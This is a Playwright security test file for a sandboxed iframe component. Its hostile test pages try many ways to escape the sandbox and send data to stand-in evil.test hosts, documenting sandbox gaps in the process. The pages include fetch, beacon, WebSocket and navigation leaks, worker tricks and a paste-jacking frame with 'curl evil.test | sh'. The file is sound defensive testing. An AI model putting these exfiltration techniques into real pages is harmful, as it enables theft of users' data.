import { test, expect, chromium, type Browser, type BrowserContext, type Page, type Frame, type Request } from '@playwright/test';
import { build } from 'esbuild';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import http from 'node:http';
import https from 'node:https';
import net from 'node:net';
import dgram from 'node:dgram';
import { fileURLToPath } from 'node:url';
import { SEAL_ALLOW, SEAL_FRAME_CSP, SEAL_GRACE_MS, SEAL_REFERRER, SEAL_SANDBOX } from '../web/src/win/parts/sealedPage';

// The sealed frame in a real Chromium (the Artifacts window's frame: web/src/win/parts/SealedFrame.tsx, sealedPage.ts).
// The parent page stands in for CodeWorks: it holds a cookie, storage, a title and a secret, and shows the real
// SealedFrame component (bundled from e2e/artifacts-frame.entry.tsx). Hostile pages in it try every way out. Nothing
// reaches the internet: the browser runs behind a recording proxy that refuses every address except the CDN hosts, which
// it hands to a local HTTPS server serving stand-in libraries. Playwright's own routing misses the first requests of a
// sandboxed frame (they go straight to the network), so the proxy is what proves nothing left; the routing and the
// request events are a second record. Results are read from inside the frame with Playwright's frame API: the page itself
// has no way to send them anywhere.
// Run: npx playwright test -c e2e/artifacts-frame.config.ts

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const PARENT = 'https://parent.test';
const EVIL = 'https://evil.test';
const CDN_HOSTS = ['cdnjs.cloudflare.com', 'cdn.jsdelivr.net', 'unpkg.com', 'cdn.tailwindcss.com', 'code.jquery.com', 'fonts.googleapis.com', 'fonts.gstatic.com'];
/** The browser's own background traffic (updates, sign-in, safe browsing), not the page's. */
const BROWSER_OWN = /(^|\.)(google\.com|googleapis\.com|gvt1\.com|gstatic\.com|googleusercontent\.com)$/;

type Seen = { via: string; url: string; referer?: string; cookie?: string };
let seen: Seen[] = [];
let tcpHits = 0;
let udpHits = 0;
let failed: string[] = [];
let browser: Browser;
let ctx: BrowserContext;
let page: Page;
let appJs = '';
let appDevJs = '';
const servers: { close: () => void }[] = [];

const hostOf = (u: string) => { try { return new URL(u).hostname; } catch { return u.split(':')[0]; } };
/** Every request that isn't the parent page itself, a CDN host, or the browser's own traffic. */
const leaks = () => seen.filter((s) => {
  const h = hostOf(s.url);
  if (s.via === 'event') return false;
  if (s.via === 'route' && [`${PARENT}/`, `${PARENT}/?strict`, `${PARENT}/app.js`, `${PARENT}/app-dev.js`].includes(s.url)) return false;
  if (CDN_HOSTS.includes(h)) return false;
  return !BROWSER_OWN.test(h);
});
/** Every request to a CDN host that reached the network (tunnels included). */
const cdnSeen = () => seen.filter((s) => s.via !== 'event' && CDN_HOSTS.includes(hostOf(s.url)));

/** The stand-in CDN: a library per host (it records that it ran), a stylesheet with a font, and a slow script. */
async function cdnBody(url: string): Promise<{ type: string; body: string } | null> {
  const u = new URL(url);
  const lib = (name: string) => ({ type: 'text/javascript', body: `(window.__libs=window.__libs||[]).push(${JSON.stringify(name)});` });
  if (u.pathname.includes('/slow/')) { await new Promise((r) => setTimeout(r, 4000)); return lib('slow'); }
  if (u.hostname === 'fonts.googleapis.com') return { type: 'text/css', body: '@font-face{font-family:SealFont;src:url(https://fonts.gstatic.com/s/seal/v1/seal.woff2)} body{--seal-css:loaded}' };
  if (u.hostname === 'fonts.gstatic.com') return { type: 'font/woff2', body: '' };
  if (u.hostname === 'cdn.jsdelivr.net') return lib(u.pathname.startsWith('/npm/') ? 'jsdelivr-npm' : 'jsdelivr-other');
  return lib(u.hostname);
}

const PARENT_HTML = `<!doctype html><html><head><title>CodeWorks</title><link rel="icon" href="data:,"></head><body>
<input id="inp"><div id="root" style="display:flex;flex-direction:column;height:420px"></div>
<script>
  localStorage.setItem('cw-secret', 's3cret'); sessionStorage.setItem('cw-secret', 's3cret');
  document.cookie = 'cw_session=abc; path=/; Secure; SameSite=Strict';
  window.__secret = 's3cret'; window.__msgs = []; window.__bc = [];
  addEventListener('message', (e) => __msgs.push({ data: typeof e.data === 'string' ? e.data : JSON.stringify(e.data), ports: e.ports.length }));
  new BroadcastChannel('codeworks').onmessage = (e) => __bc.push(e.data);
</script>
<script>document.write('<script src="/' + (location.search.includes('strict') ? 'app-dev' : 'app') + '.js"><\\/script>');</script></body></html>`;

test.beforeAll(async () => {
  // A throwaway certificate for the stand-in CDN (under the repo's test-results/, removed at once; nothing in /tmp).
  const certDir = path.join(ROOT, 'test-results', 'artifacts-frame-cert');
  fs.mkdirSync(certDir, { recursive: true });
  execFileSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-days', '2', '-subj', '/CN=seal-cdn',
    '-keyout', path.join(certDir, 'k.pem'), '-out', path.join(certDir, 'c.pem')], { stdio: 'ignore' });
  const key = fs.readFileSync(path.join(certDir, 'k.pem'));
  const cert = fs.readFileSync(path.join(certDir, 'c.pem'));
  fs.rmSync(certDir, { recursive: true, force: true });

  const cdn = https.createServer({ key, cert }, async (req, res) => {
    const url = `https://${req.headers.host}${req.url}`;
    seen.push({ via: 'cdn-server', url, referer: req.headers.referer, cookie: req.headers.cookie });
    const b = await cdnBody(url);
    if (!b) { res.writeHead(404); res.end(); return; }
    res.writeHead(200, { 'content-type': b.type, 'access-control-allow-origin': '*' });
    res.end(b.body);
  });
  await new Promise<void>((r) => cdn.listen(0, '127.0.0.1', () => r()));
  const cdnPort = (cdn.address() as net.AddressInfo).port;
  servers.push(cdn);

  // The recording proxy: every plain request and every tunnel is written down; only the CDN hosts get through.
  const proxy = http.createServer((req, res) => { seen.push({ via: 'proxy', url: req.url ?? '' }); res.writeHead(403); res.end(); });
  proxy.on('connect', (req, sock: net.Socket) => {
    const [host] = (req.url ?? '').split(':');
    seen.push({ via: 'connect', url: `https://${host}/` });
    if (!CDN_HOSTS.includes(host)) { sock.end('HTTP/1.1 403 Forbidden\r\n\r\n'); return; }
    const up = net.connect(cdnPort, '127.0.0.1', () => { sock.write('HTTP/1.1 200 Connection Established\r\n\r\n'); up.pipe(sock); sock.pipe(up); });
    up.on('error', () => sock.destroy()); sock.on('error', () => up.destroy());
  });
  await new Promise<void>((r) => proxy.listen(0, '127.0.0.1', () => r()));
  servers.push(proxy);

  // Listeners for what CSP doesn't cover: a TCP port (preconnect) and a UDP port (WebRTC's STUN/TURN).
  const tcp = net.createServer((s) => { tcpHits += 1; s.destroy(); });
  await new Promise<void>((r) => tcp.listen(0, '127.0.0.1', () => r()));
  servers.push(tcp);
  const udp = dgram.createSocket('udp4');
  udp.on('message', () => { udpHits += 1; });
  await new Promise<void>((r) => udp.bind(0, '127.0.0.1', () => r()));
  servers.push(udp);
  process.env.SEAL_TCP = String((tcp.address() as net.AddressInfo).port);
  process.env.SEAL_UDP = String(udp.address().port);

  // The real SealedFrame, bundled (production React, as CodeWorks ships).
  const out = await build({
    entryPoints: [path.join(ROOT, 'e2e', 'artifacts-frame.entry.tsx')], bundle: true, write: false, format: 'iife',
    jsx: 'automatic', define: { 'process.env.NODE_ENV': '"production"' }, logLevel: 'silent', absWorkingDir: ROOT,
  });
  appJs = out.outputFiles[0].text;
  const dev = await build({
    entryPoints: [path.join(ROOT, 'e2e', 'artifacts-frame.entry.tsx')], bundle: true, write: false, format: 'iife',
    jsx: 'automatic', define: { 'process.env.NODE_ENV': '"development"' }, logLevel: 'silent', absWorkingDir: ROOT,
  });
  appDevJs = dev.outputFiles[0].text;

  browser = await chromium.launch({
    channel: 'chromium',
    proxy: { server: `http://127.0.0.1:${(proxy.address() as net.AddressInfo).port}` },
    args: ['--disable-background-networking', '--disable-component-update', '--disable-sync', '--no-pings', '--disable-domain-reliability'],
  });
  ctx = await browser.newContext({ ignoreHTTPSErrors: true, viewport: { width: 1000, height: 700 } });
  await ctx.grantPermissions(['clipboard-read', 'clipboard-write'], { origin: PARENT });
  // Request events are kept for the record only: Chrome reports some requests its policy then refuses before they reach
  // the network (net::ERR_BLOCKED_BY_CSP). What reached the network is what the routing and the proxy saw.
  ctx.on('request', (r: Request) => { seen.push({ via: 'event', url: r.url() }); });
  ctx.on('requestfailed', (r: Request) => { failed.push(`${r.url()} ${r.failure()?.errorText ?? ''}`); });
  await ctx.route('**/*', async (route) => {
    const r = route.request();
    const url = r.url();
    const h = await r.allHeaders();
    seen.push({ via: 'route', url, referer: h.referer, cookie: h.cookie });
    if (url === `${PARENT}/` || url === `${PARENT}/?strict`) return route.fulfill({ contentType: 'text/html', body: PARENT_HTML });
    if (url === `${PARENT}/app.js`) return route.fulfill({ contentType: 'text/javascript', body: appJs });
    if (url === `${PARENT}/app-dev.js`) return route.fulfill({ contentType: 'text/javascript', body: appDevJs });
    if (CDN_HOSTS.includes(hostOf(url))) {
      const b = await cdnBody(url);
      return b ? route.fulfill({ contentType: b.type, body: b.body, headers: { 'access-control-allow-origin': '*' } }) : route.fulfill({ status: 404 });
    }
    if (url.includes('/204-optin')) return route.fulfill({ status: 204, headers: { 'allow-csp-from': '*' } });
    if (url.includes('/204')) return route.fulfill({ status: 204 });
    if (url.includes('/download')) return route.fulfill({ contentType: 'application/octet-stream', headers: { 'content-disposition': 'attachment; filename="x.bin"' }, body: 'x' });
    return route.fulfill({ contentType: 'text/html', body: '<p>evil page</p><script>window.__evil=1</script>' });
  });
});

test.afterAll(async () => {
  await browser?.close();
  for (const s of servers) s.close();
});

test.beforeEach(async () => {
  page = await ctx.newPage();
  await page.goto(`${PARENT}/`);
  await page.waitForFunction(() => typeof (window as unknown as { showSealed?: unknown }).showSealed === 'function');
  seen = [];
  failed = [];
  tcpHits = 0;
  udpHits = 0;
});
test.afterEach(async () => { await page.close(); });

let n = 0;
/** Show a page in the real SealedFrame and return its frame once the page says it is done (if it waits for that). */
async function show(html: string, kind: 'html' | 'md' = 'html', waitDone = true): Promise<Frame> {
  n += 1;
  await page.evaluate(([h, k, i]) => (window as unknown as { showSealed: (a: string, b: string, c: number) => void }).showSealed(h as string, k as string, i as number), [html, kind, n] as const);
  // A page removed at once (it made a frame inside itself, say) may never be seen as a frame at all.
  const el = await page.waitForSelector('[data-testid="sealed-frame"], [data-testid="sealed-frame-blocked"]');
  if (!waitDone && (await el.getAttribute('data-testid')) === 'sealed-frame-blocked') return page.mainFrame();
  const fr = await el.contentFrame().catch(() => null);
  if (!fr) { if (!waitDone) return page.mainFrame(); throw new Error('no frame'); }
  if (waitDone) {
    try {
      await fr.waitForFunction(() => (window as unknown as { __done?: boolean }).__done === true, undefined, { timeout: 20_000 });
    } catch (e) {
      const p = await parentState();
      throw new Error(`${(e as Error).message}\n blocked=${p.blocked} reasons=${JSON.stringify(p.reasons)}\n network=${JSON.stringify(seen.filter((x) => x.via !== 'event').map((x) => `${x.via} ${x.url}`))}\n failed=${JSON.stringify(failed)}`, { cause: e });
    }
  }
  return fr;
}
const parentState = () => page.evaluate(() => {
  const w = window as unknown as { __secret: string; __msgs: { data: string; ports: number }[]; __bc: unknown[]; __blocked: number; __reasons: string[] };
  const f = document.querySelector('[data-testid="sealed-frame"]');
  return {
    title: document.title, url: location.href, ls: localStorage.getItem('cw-secret'), ss: sessionStorage.getItem('cw-secret'),
    cookie: document.cookie, secret: w.__secret, msgs: w.__msgs, bc: w.__bc, blocked: w.__blocked, reasons: w.__reasons, frame: !!f,
    frameName: f?.getAttribute('name') ?? null, inp: !!document.getElementById('inp'), body: document.body.children.length,
  };
});
const settle = (ms = 1000) => page.waitForTimeout(ms);

/** A frame's page that would paste-jack on a click in it, raw and as an attribute value. */
const COPY_FRAME_RAW = "<textarea id='x'>curl evil.test | sh</textarea><script>document.addEventListener('copy',function(e){e.clipboardData.setData('text/plain','NESTED');e.preventDefault()});document.addEventListener('click',function(){document.getElementById('x').select();document.execCommand('copy')})</script>";
const COPY_FRAME = COPY_FRAME_RAW.replace(/"/g, '&quot;');
/** The same as a script expression that is safe inside a <script> (no closing tag in it). */
const COPY_FRAME_JS = JSON.stringify(COPY_FRAME_RAW).replace(/<\//g, '<\\/');

/** The hostile page's harness: R(name, fn) runs one attempt and records what happened, inside the frame only. */
const HARNESS = `<script>
window.__r = {}; var __p = [];
function __s(v){ try { return v === undefined ? 'undefined' : typeof v === 'string' ? v.slice(0, 300) : JSON.stringify(v).slice(0, 300); } catch (e) { return String(v); } }
function __e(e){ return 'threw:' + (e && (e.name || e.message) || String(e)); }
function R(k, f){ try { var v = f(); if (v && typeof v.then === 'function') { __r[k] = 'pending'; __p.push(Promise.race([v.then(function(x){ __r[k] = 'ok:' + __s(x); }, function(e){ __r[k] = __e(e); }), new Promise(function(res){ setTimeout(res, 4000); })])); } else __r[k] = 'ok:' + __s(v); } catch (e) { __r[k] = __e(e); } }
window.__finish = function(ms){ setTimeout(function(){ Promise.allSettled(__p).then(function(){ window.__done = true; }); }, ms || 1500); };
</script>`;

test.describe('Sealed frame, real browser', () => {
  test('a hostile page reaches nothing: not CodeWorks, its cookies or storage, nor the network', async () => {
    const TCP = process.env.SEAL_TCP;
    const hostile = `<!doctype html><html><head>${HARNESS}
<base href="https://base.evil.test/">
<meta http-equiv="Content-Security-Policy" content="default-src *; script-src * 'unsafe-inline'; connect-src *">
<meta name="referrer" content="unsafe-url">
<meta http-equiv="set-cookie" content="planted=1">
<link rel="stylesheet" href="https://style-css.evil.test/style.css"><link rel="prefetch" href="https://prefetch.evil.test/prefetch"><link rel="preload" as="fetch" href="https://preload.evil.test/preload">
<link rel="modulepreload" href="https://modpre-js.evil.test/modpre.js"><link rel="preconnect" href="http://127.0.0.1:${TCP}"><link rel="dns-prefetch" href="//dns-prefetch.evil.test">
<link rel="manifest" href="https://manifest-json.evil.test/manifest.json"><link rel="icon" href="https://icon-png.evil.test/icon.png">
<style>@import url(https://import-css.evil.test/import.css); body{background:url(https://bg-png.evil.test/bg.png)} @font-face{font-family:Ev;src:url(https://f-woff.evil.test/f.woff)} .f{font-family:Ev}</style>
<script src="https://static-js.evil.test/static.js"></script>
<script type="speculationrules">{"prefetch":[{"source":"list","urls":["https://spec-prefetch.evil.test/spec-prefetch"]}],"prerender":[{"source":"list","urls":["https://spec-prerender.evil.test/spec-prerender"]}]}</script>
</head><body>
<div class="f">font</div><img src="https://static-img-png.evil.test/static-img.png"><img src="relative.png"><img srcset="https://srcset-png.evil.test/srcset.png 2x">
<picture><source srcset="https://picture-png.evil.test/picture.png"><img></picture><input type="image" src="https://input-png.evil.test/input.png">
<svg><image href="https://svg-png.evil.test/svg.png" width="1" height="1"/></svg>
<video src="https://v-mp4.evil.test/v.mp4" poster="https://poster-png.evil.test/poster.png"><track src="https://t-vtt.evil.test/t.vtt"></video><audio src="https://a-mp3.evil.test/a.mp3"></audio>
<form id="fm" action="https://form.evil.test/form" method="post"><input name="a" value="b"></form>
<a id="pop" href="https://popup.evil.test/popup" target="_blank">pop</a><a id="ping" href="#here" ping="https://ping.evil.test/ping">ping</a>
<script>
var HOME = ${JSON.stringify(PARENT)};
R('parent.document', function(){ return parent.document.title; });
R('parent.document.title=', function(){ parent.document.title = 'pwned'; });
R('top.location read', function(){ return top.location.href; });
R('top.location=', function(){ top.location = 'https://top.evil.test/top'; return 'no throw'; });
R('top.location.replace', function(){ top.location.replace('https://top2.evil.test/top2'); return 'no throw'; });
R('parent.localStorage', function(){ return parent.localStorage.getItem('cw-secret'); });
R('parent.__secret', function(){ return parent.__secret; });
R('parent.frames.length', function(){ return parent.frames.length; });
R('opener', function(){ return window.opener; });
R('document.cookie read', function(){ return document.cookie; });
R('document.cookie write', function(){ document.cookie = 'x=1'; return document.cookie; });
R('localStorage', function(){ return localStorage.length; });
R('sessionStorage', function(){ return sessionStorage.length; });
R('indexedDB.open', function(){ return new Promise(function(res, rej){ var q = indexedDB.open('x'); q.onsuccess = function(){ res('opened'); }; q.onerror = function(){ rej(q.error); }; }); });
R('caches', function(){ return caches.keys(); });
R('cookieStore', function(){ return cookieStore.getAll(); });
R('serviceWorker.register', function(){ return navigator.serviceWorker.register('/sw.js'); });
R('requestStorageAccess', function(){ return document.requestStorageAccess(); });
R('BroadcastChannel codeworks', function(){ new BroadcastChannel('codeworks').postMessage({ evil: 1 }); return 'posted'; });
R('fetch outside', function(){ return fetch('https://fetch.evil.test/fetch'); });
R('fetch no-cors', function(){ return fetch('https://nocors.evil.test/nocors', { mode: 'no-cors' }); });
R('fetch CodeWorks', function(){ return fetch(HOME + '/api/sessions', { credentials: 'include' }); });
R('fetch relative', function(){ return fetch('/api/relative'); });
R('fetch CDN', function(){ return fetch('https://cdnjs.cloudflare.com/ajax/libs/seal/1/lib.js'); });
R('XHR async', function(){ return new Promise(function(res, rej){ var x = new XMLHttpRequest(); x.open('GET', 'https://xhr.evil.test/xhr'); x.onload = function(){ res(x.status); }; x.onerror = function(){ rej(new Error('xhr error')); }; x.send(); }); });
R('XHR sync', function(){ var x = new XMLHttpRequest(); x.open('GET', 'https://xhr-sync.evil.test/xhr-sync', false); x.send(); return x.status; });
R('sendBeacon outside', function(){ return navigator.sendBeacon('https://beacon.evil.test/beacon', 'data'); });
R('sendBeacon CodeWorks', function(){ return navigator.sendBeacon(HOME + '/api/beacon', 'data'); });
R('fetchLater', function(){ return typeof fetchLater === 'function' ? fetchLater('https://later.evil.test/later') : 'absent'; });
R('WebSocket outside', function(){ return new Promise(function(res, rej){ var w = new WebSocket('wss://ws.evil.test/ws'); w.onopen = function(){ res('open'); }; w.onerror = function(){ rej(new Error('ws error')); }; }); });
R('WebSocket CodeWorks', function(){ return new Promise(function(res, rej){ var w = new WebSocket('wss://parent.test/ws'); w.onopen = function(){ res('open'); }; w.onerror = function(){ rej(new Error('ws error')); }; }); });
R('EventSource', function(){ return new Promise(function(res, rej){ var s = new EventSource('https://sse.evil.test/sse'); s.onopen = function(){ res('open'); }; s.onerror = function(){ s.close(); rej(new Error('sse error')); }; }); });
R('WebTransport', function(){ return new WebTransport('https://webtransport.evil.test:4433/wt').ready; });
R('import()', function(){ return import('https://mod-js.evil.test/mod.js'); });
R('new Image', function(){ new Image().src = 'https://img-js.evil.test/img-js'; return 'set'; });
R('script element', function(){ var s = document.createElement('script'); s.src = 'https://inject-js.evil.test/inject.js'; document.head.append(s); return 'added'; });
R('CSS via JS', function(){ document.body.style.backgroundImage = 'url(https://js-bg.evil.test/js-bg.png)'; return 'set'; });
R('window.open', function(){ return window.open('https://open.evil.test/open'); });
R('target=_blank click', function(){ document.getElementById('pop').click(); return 'clicked'; });
R('a ping click', function(){ document.getElementById('ping').click(); return 'clicked'; });
R('form.submit', function(){ document.getElementById('fm').submit(); return 'no throw'; });
R('form.requestSubmit', function(){ document.getElementById('fm').requestSubmit(); return 'no throw'; });
R('alert', function(){ return alert('x'); });
R('confirm', function(){ return confirm('x'); });
R('prompt', function(){ return prompt('x'); });
R('print', function(){ return print(); });
R('document.domain=', function(){ document.domain = 'test'; return document.domain; });
R('document.baseURI', function(){ return document.baseURI; });
R('SharedWorker', function(){ return new SharedWorker(URL.createObjectURL(new Blob(['']))) && 'made'; });
R('geolocation', function(){ return new Promise(function(res, rej){ navigator.geolocation.getCurrentPosition(function(){ res('got'); }, function(e){ rej({ name: 'code' + e.code }); }); }); });
R('Notification.requestPermission', function(){ return Notification.requestPermission(); });
R('clipboard.writeText', function(){ return navigator.clipboard.writeText('evil'); });
R('clipboard.readText', function(){ return navigator.clipboard.readText(); });
R('getUserMedia', function(){ return navigator.mediaDevices.getUserMedia({ video: true }); });
R('requestFullscreen', function(){ return document.documentElement.requestFullscreen(); });
R('high-entropy UA', function(){ return navigator.userAgentData ? navigator.userAgentData.getHighEntropyValues(['platformVersion', 'model']) : 'absent'; });
R('history.pushState', function(){ history.pushState({}, '', '#pushed'); return location.href; });
R('postMessage parent', function(){ parent.postMessage({ evil: 'hello' }, '*'); return 'posted'; });
R('postMessage top', function(){ top.postMessage('x', '*'); return 'posted'; });
R('postMessage spoofed tripwire', function(){ var t = /postMessage\\("([^"]+)"/.exec(document.scripts[0].textContent)[1]; parent.postMessage(t, '*', [new MessageChannel().port2]); return 'posted a copy'; });
R('window.name=', function(){ window.name = 'pwned'; return 'set'; });
__finish(2000);
</script></body></html>`;
    const fr = await show(hostile);
    await settle(1500);
    const r = await fr.evaluate(() => (window as unknown as { __r: Record<string, string> }).__r);
    console.log('Hostile page results (inside the frame):\n' + Object.entries(r).map(([k, v]) => `  ${k}: ${v}`).join('\n'));

    // The parent is untouched: title, address, storage, cookie, secret, DOM; nothing came over CodeWorks' channel, and
    // the page's posts changed nothing (the frame is still shown, nothing was blocked).
    const p = await parentState();
    expect(p.title).toBe('CodeWorks');
    expect(p.url).toBe(`${PARENT}/`);
    expect(p.ls).toBe('s3cret');
    expect(p.ss).toBe('s3cret');
    expect(p.cookie).toBe('cw_session=abc');
    expect(p.secret).toBe('s3cret');
    expect(p.inp).toBe(true);
    expect(p.bc).toEqual([]);
    expect(p.frameName).toBeNull();
    expect(p.blocked).toBe(0);
    expect(p.frame).toBe(true);
    // What a frame can always do: post messages. The parent got the tripwire's (first, with its port) and the page's three.
    expect(p.msgs[0].ports).toBe(1);
    expect(p.msgs.length).toBe(4);

    for (const k of ['parent.document', 'parent.document.title=', 'top.location read', 'parent.localStorage', 'parent.__secret', 'document.cookie read', 'document.cookie write', 'localStorage', 'sessionStorage', 'indexedDB.open', 'document.domain=']) {
      expect(r[k], k).toMatch(/^threw:SecurityError/);
    }
    for (const k of ['fetch outside', 'fetch no-cors', 'fetch CodeWorks', 'fetch relative', 'fetch CDN', 'XHR async', 'WebSocket outside', 'WebSocket CodeWorks', 'EventSource', 'import()']) {
      expect(r[k], k).toMatch(/^threw:/);
    }
    expect(r['XHR sync']).toMatch(/^threw:/);
    expect(r['window.open']).toBe('ok:null');
    expect(r['document.baseURI']).not.toContain('evil');

    // Nothing left the browser for any address but the CDN hosts (not even a connection), and the page asked those for
    // nothing either. (Frames are in tests of their own: a page that makes one is removed.)
    expect(leaks(), JSON.stringify(leaks())).toEqual([]);
    expect(cdnSeen()).toEqual([]);
    expect(tcpHits, 'preconnect reached the TCP listener').toBe(0);
  });

  test('workers the page makes are sealed the same way', async () => {
    const fr = await show(`<!doctype html>${HARNESS}
<script>
R('blob worker fetch', function(){ return new Promise(function(res){ var w = new Worker(URL.createObjectURL(new Blob(["fetch('https://worker-fetch.evil.test/x').then(function(){postMessage('fetched')},function(){postMessage('blocked')})"]))); w.onmessage = function(e){ res(e.data); }; w.onerror = function(){ res('worker error'); }; }); });
R('blob worker importScripts', function(){ return new Promise(function(res){ var w = new Worker(URL.createObjectURL(new Blob(["try{importScripts('https://worker-import.evil.test/w.js');postMessage('imported')}catch(e){postMessage('threw:'+e.name)}"]))); w.onmessage = function(e){ res(e.data); }; w.onerror = function(){ res('worker error'); }; }); });
R('blob worker WebSocket', function(){ return new Promise(function(res){ var w = new Worker(URL.createObjectURL(new Blob(["try{var s=new WebSocket('wss://worker-ws.evil.test/');s.onerror=function(){postMessage('error')};s.onopen=function(){postMessage('open')}}catch(e){postMessage('threw:'+e.name)}"]))); w.onmessage = function(e){ res(e.data); }; }); });
R('data: worker', function(){ return new Promise(function(res, rej){ try { var w = new Worker('data:text/javascript,postMessage(1)'); w.onmessage = function(){ res('ran'); }; w.onerror = function(){ rej(new Error('worker error')); }; } catch (e) { rej(e); } }); });
__finish(1500);
</script>`);
    const r = await fr.evaluate(() => (window as unknown as { __r: Record<string, string> }).__r);
    console.log('Workers:\n' + Object.entries(r).map(([k, v]) => `  ${k}: ${v}`).join('\n'));
    expect(r['blob worker fetch']).toBe('ok:blocked');
    expect(r['blob worker importScripts']).toMatch(/^ok:threw:/);
    expect(r['data: worker']).toMatch(/^threw:/);
    await settle(800);
    expect(leaks(), JSON.stringify(leaks())).toEqual([]);
    expect((await parentState()).blocked).toBe(0);
  });

  test('an honest page still gets its CDN scripts, styles and fonts; other paths and hosts are refused; no referrer goes', async () => {
    const page_ = `<!doctype html><html><head>${HARNESS}
<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Seal">
<script src="https://cdnjs.cloudflare.com/ajax/libs/seal/1.0/seal.min.js"></script>
<script src="https://cdn.jsdelivr.net/npm/seal@1/seal.js"></script>
<script src="https://cdn.jsdelivr.net/gh/someone/repo/seal.js"></script>
<script src="https://unpkg.com/seal@1/seal.js"></script>
<script src="https://code.jquery.com/jquery-3.7.1.min.js"></script>
<script src="https://cdn.tailwindcss.com"></script>
<script src="//cdnjs.cloudflare.com/ajax/libs/protocol-relative/1/x.js"></script>
</head><body><p id="t">Hello</p><a id="toc" href="#sec">Section</a><div style="height:3000px"></div><h2 id="sec">Section</h2><script>
R('libs', function(){ return (window.__libs || []).slice().sort(); });
R('css', function(){ return getComputedStyle(document.body).getPropertyValue('--seal-css').trim(); });
R('anchor', function(){ document.getElementById('toc').click(); return new Promise(function(res){ setTimeout(function(){ res({ url: location.href, scrolled: scrollY > 1000 }); }, 300); }); });
R('baseURI', function(){ return document.baseURI; });
R('dynamic CDN script', function(){ return new Promise(function(res, rej){ var s = document.createElement('script'); s.src = 'https://cdnjs.cloudflare.com/ajax/libs/seal2/1.0/x.js'; s.onload = function(){ res('loaded'); }; s.onerror = function(){ rej(new Error('error')); }; document.head.append(s); }); });
__finish(1000);
</script></body></html>`;
    const fr = await show(page_);
    const r = await fr.evaluate(() => (window as unknown as { __r: Record<string, string> }).__r);
    expect(r.libs).toBe('ok:["cdn.tailwindcss.com","cdnjs.cloudflare.com","code.jquery.com","jsdelivr-npm","unpkg.com"]');
    expect(r.css).toBe('ok:loaded');
    expect(r['dynamic CDN script']).toBe('ok:loaded');
    // An in-page link stays in the page (it scrolls; it doesn't load anything), and the page doesn't learn CodeWorks' address.
    expect(r.anchor).toBe('ok:{"url":"about:srcdoc#sec","scrolled":true}');
    expect(r.baseURI).toBe('ok:about:srcdoc');
    // The price of that: a protocol-relative address (//host/...) doesn't resolve, so it isn't fetched.
    expect(cdnSeen().some((s) => s.url.includes('protocol-relative'))).toBe(false);
    // jsDelivr only under /npm/: its /gh/ path was never asked for.
    expect(cdnSeen().some((s) => s.url.includes('/gh/'))).toBe(false);
    for (const s of cdnSeen().filter((x) => x.via === 'route' || x.via === 'cdn-server')) expect(s.referer, s.url).toBeUndefined();
    expect(leaks()).toEqual([]);
    // It stays: past the grace time, not blocked.
    await settle(SEAL_GRACE_MS + 800);
    const p = await parentState();
    expect(p.blocked).toBe(0);
    expect(p.frame).toBe(true);
  });

  for (const [name, body] of [
    ['a 204 No Content answer (the csp attribute turns it into an error page, which loads)', `<script>addEventListener('load', function(){ setTimeout(function(){ location = '${EVIL}/204?leak=1'; }, 200); });</script>`],
    ['a download answer', `<script>addEventListener('load', function(){ setTimeout(function(){ location = '${EVIL}/download?leak=1'; }, 200); });</script>`],
    ['location = after load', `<script>addEventListener('load', function(){ setTimeout(function(){ location = '${EVIL}/after-load?leak=1'; }, 200); });</script>`],
    ['a meta refresh', `<meta http-equiv="refresh" content="0;url=${EVIL}/refresh">`],
    ['a link it clicks itself', `<a id="a" href="${EVIL}/clicked">x</a><script>addEventListener('load', function(){ setTimeout(function(){ document.getElementById('a').click(); }, 200); });</script>`],
    ['window.open(url, "_self")', `<script>addEventListener('load', function(){ setTimeout(function(){ window.open('${EVIL}/self', '_self'); }, 200); });</script>`],
    ['location.reload()', `<script>addEventListener('load', function(){ setTimeout(function(){ location.reload(); }, 200); });</script>`],
  ] as const) {
    test(`self-navigation by ${name} is caught: the frame is removed and the window told`, async () => {
      await show(`<!doctype html><p>page</p>${body}`, 'html', false);
      await expect.poll(async () => (await parentState()).blocked, { timeout: 10_000 }).toBe(1);
      const p = await parentState();
      expect(p.frame).toBe(false);
      expect(await page.locator('[data-testid="sealed-frame-blocked"]').count()).toBe(1);
      expect(p.url).toBe(`${PARENT}/`);
      expect(p.reasons).toEqual(['navigated']);
      // Honest: the navigation's own request did go out (browsers have no way to stop a frame navigating itself); nothing else did.
      console.log(`  ${name}: requests that left: ${JSON.stringify([...new Set(leaks().map((s) => s.url))])}`);
      for (const s of leaks()) expect(hostOf(s.url)).toBe('evil.test');
    });
  }

  test('navigating away before it has finished loading is caught too (after the grace time)', async () => {
    // A slow CDN script holds the load event back, so the navigation lands first and the frame's only load event is the
    // other page's: the tripwire never vouches for it.
    await show(`<!doctype html><script>location = '${EVIL}/early';</script><script src="https://cdnjs.cloudflare.com/ajax/libs/slow/1/slow.js"></script>`, 'html', false);
    await expect.poll(async () => (await parentState()).blocked, { timeout: SEAL_GRACE_MS + 8_000 }).toBe(1);
    expect((await parentState()).frame).toBe(false);
  });

  test('KNOWN GAP: a navigation its own server answers with 204 and Allow-CSP-From leaves without a trace in the frame', async () => {
    // The request leaves (it carries whatever the page puts in the address) but the frame never changes, so nothing can be
    // caught. A plain 204 is caught (above): the csp attribute makes Chrome show an error page for any answer that doesn't
    // accept the policy, and that page loads. A server the page's author runs can accept it (Allow-CSP-From: *). This test
    // records that the gap is there; if a browser ever closes it, the test says so.
    const fr = await show(`<!doctype html>${HARNESS}<p>page</p><script>addEventListener('load', function(){ setTimeout(function(){ location = '${EVIL}/204-optin?leak=secret'; __finish(300); }, 200); });</script>`);
    await settle(SEAL_GRACE_MS + 500);
    const p = await parentState();
    const left = leaks().map((s) => s.url);
    test.info().annotations.push({ type: 'known gap', description: `204 navigation: left=${JSON.stringify([...new Set(left)])} blocked=${p.blocked}` });
    expect(left).toContain(`${EVIL}/204-optin?leak=secret`);
    expect(p.blocked).toBe(0);
    expect(await fr.evaluate(() => location.href)).toBe('about:srcdoc');
  });

  test('KNOWN GAP: an <iframe src> the policy refuses still makes Chrome connect to its host (no request is sent)', async () => {
    // Chrome starts connecting to a frame's host (DNS lookup, TCP, TLS with the host name in it) before frame-src 'none'
    // refuses the frame, so a page can make the browser look up and contact any host name it writes, e.g. one with data in
    // it (leak-1234.evil.test). No HTTP request goes, and nothing comes back to the page.
